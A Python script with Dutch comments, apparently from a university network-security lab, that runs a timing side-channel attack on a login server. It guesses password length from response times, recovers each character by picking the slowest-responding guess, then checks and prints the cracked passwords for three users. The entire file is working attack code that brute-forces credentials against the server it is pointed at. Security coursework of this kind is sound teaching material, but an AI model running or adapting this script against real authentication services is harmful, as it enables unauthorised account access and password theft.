"""
Quick test 4 (short): Test crack algoritme op eerste 3 gebruikers
"""
import sys
sys.path.insert(0, '/mnt/c/Users/HP/Documents/Python/VSCode/Hanze/NetSec/H7')

from client import call_server
import time
import string

CHARS = string.ascii_lowercase + string.digits
USERS = ['user1', 'user2', 'user3']  # Alleen eerste 3

def measure_response_time(username, password, samples=2):
    times = []
    for _ in range(samples):
        start = time.time()
        result = call_server(username, password)
        elapsed = (time.time() - start) * 1000
        times.append(elapsed)
    return sum(times) / len(times), result

def crack_password_for_user(username):
    print(f"\n{'='*70}")
    print(f"Cracking: {username}")
    print(f"{'='*70}")
    
    # Stap 1: Bepaal lengte
    print("\nStap 1: Bepaal lengte (test 4-15)")
    length_timings = []
    for length in range(4, 16):
        test_pwd = 'x' * length
        avg_time, _ = measure_response_time(username, test_pwd, samples=1)
        length_timings.append((length, avg_time))
    
    length_timings.sort(key=lambda x: x[1], reverse=True)
    best_length = length_timings[0][0]
    
    print(f"  Top 3 lengtes:")
    for i, (l, t) in enumerate(length_timings[:3], 1):
        print(f"    {i}. Lengte {l}: {t:.2f}ms")
    print(f"  → Geschatte lengte: {best_length}")
    
    # Stap 2: Kraak karakters
    print(f"\nStap 2: Kraak {best_length} karakters...")
    cracked = ""
    
    for position in range(best_length):
        print(f"  Pos {position+1}/{best_length}: ", end='', flush=True)
        
        timings = []
        for char in CHARS:
            remaining = best_length - len(cracked) - 1
            test_pwd = cracked + char + ('x' * remaining)
            avg_time, _ = measure_response_time(username, test_pwd, samples=1)
            timings.append((char, avg_time))
        
        timings.sort(key=lambda x: x[1], reverse=True)
        best_char = timings[0][0]
        cracked += best_char
        
        print(f"'{best_char}' ({timings[0][1]:.1f}ms) → '{cracked}'")
    
    # Verify
    print(f"\n  Verificatie '{cracked}'...", end=' ', flush=True)
    _, result = measure_response_time(username, cracked, samples=2)
    
    if "Access Granted" in str(result):
        print("✓ CORRECT!")
        return cracked, True
    else:
        print("✗ FOUT")
        return cracked, False

print("="*70)
print("TIMING ATTACK DEMO: Crack eerste 3 gebruikers")
print("="*70)

# Check server
print("\nCheck server...", end=' ', flush=True)
_, test_result = measure_response_time('user1', 'test', samples=1)
if "Could not connect" in str(test_result):
    print("✗ FAILED - Server niet bereikbaar!")
    exit(1)
print("✓ OK")

results = {}
start = time.time()

for user in USERS:
    try:
        pwd, success = crack_password_for_user(user)
        results[user] = (pwd, success)
    except Exception as e:
        print(f"\n  ⚠️  Error: {e}")
        results[user] = ("ERROR", False)

total_time = time.time() - start

# Samenvatting
print("\n" + "="*70)
print("RESULTATEN")
print("="*70)
for user in USERS:
    if user in results:
        pwd, success = results[user]
        status = "✓" if success else "✗"
        print(f"{status} {user:<10} → '{pwd}'")

print(f"\nTijd: {total_time:.1f}s")
success_count = sum(1 for _, s in results.values() if s)
print(f"Success: {success_count}/{len(USERS)}")
